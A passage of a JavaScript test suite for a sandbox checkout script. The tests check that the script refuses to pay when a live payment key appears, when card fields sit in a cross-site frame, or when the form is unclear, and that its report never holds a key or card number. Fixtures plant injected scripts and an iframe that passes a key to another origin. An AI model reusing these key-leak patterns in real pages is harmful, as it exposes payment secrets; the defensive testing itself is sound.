      'JSON that an earlier page read',
      {
        payment: () => FORM,
        home: "<script>fetch('/settings');</script>",
        route: serving('/settings', 'application/vnd.shop+json', JSON.stringify({ key: KEY })),
      },
    ],
    [
      'the address of a frame',
      { payment: (other) => `${FORM}<iframe src="${other}/widget#key=${KEY}"></iframe>` },
    ],
    [
      'something put on the page once the card is typed',
      {
        payment: () =>
          `${FORM}${HALVES}<script>document.forms[0].addEventListener('input', () => { document.body.dataset.key = ${JOINED}; });</script>`,
      },
    ],
  ])('in %s', async (_, parts) => {
    const made = await shop(parts);
    const report = await buy(made);
    expect(outcome(report)).toEqual(['refused', 'live_key']);
    expect(report.pressed).toBe(false);
    expect(made.orders()).toBe(0);
    expect(JSON.stringify(report)).not.toContain(KEY);
  });

  test('of any of the kinds that say they are live', async () => {
    for (const key of OTHER_KEYS) {
      const made = await shop({ payment: () => `${FORM}<div data-key="${key}"></div>` });
      expect(outcome(await buy(made)), key).toEqual(['refused', 'live_key']);
      expect(made.orders()).toBe(0);
    }
  });

  test('a test key, and code that only looks for a live one, are neither', async () => {
    const made = await shop({
      payment: () =>
        `${FORM}<div data-key="${['pk', 'test', '51MadeUpForATest0000'].join('_')}"></div><script>const isLive = (key) => key.startsWith('pk_live_');</script>`,
    });
    expect(outcome(await buy(made))).toEqual(['placed', null]);
  });
});

describe('a page that is not one the script can pay on', () => {
  test('a card form in a frame from another site', async () => {
    const made = await shop({
      payment: (other) =>
        `<iframe src="${other}/card" width="400" height="200"></iframe><form method="post" action="/order"><button>Place order</button></form>`,
    });
    expect(outcome(await buy(made))).toEqual(['refused', 'payment_frame']);
    expect(made.orders()).toBe(0);
  });

  test('the same beside card fields of its own', async () => {
    const made = await shop({
      payment: (other) => `${FORM}<iframe src="${other}/card" width="400" height="200"></iframe>`,
    });
    expect(outcome(await buy(made))).toEqual(['refused', 'payment_frame']);
    expect(made.orders()).toBe(0);
  });

  test('a frame from another site that asks for no card is no reason to stop', async () => {
    const made = await shop({
      payment: (other) => `${FORM}<iframe src="${other}/map" width="400" height="200" title="Map"></iframe>`,
    });
    expect(outcome(await buy(made))).toEqual(['placed', null]);
  });

  test.each<[string, string, string]>([
    ['no card fields', FORM.replace(CARD_FIELDS, ''), 'card_fields_missing'],
    ['two sets of card fields', `${FORM}<div>${CARD_FIELDS}</div>`, 'card_fields_unclear'],
    ['no place-order control', FORM.replace('<button>Place order</button>', ''), 'place_order_missing'],
  ])('%s', async (_, payment, code) => {
    const made = await shop({ payment: () => payment });
    expect(outcome(await buy(made))).toEqual(['refused', code]);
    expect(made.orders()).toBe(0);
  });
});

test('the report is written beside the run, and holds no card', async () => {
  const made = await shop({ payment: () => FORM });
  const report = await buy(made);
  const text = await readFile(join(outDir, 'sandbox.json'), 'utf8');
  expect(JSON.parse(text)).toEqual(report);
  expect(text).not.toMatch(/4242/);
});
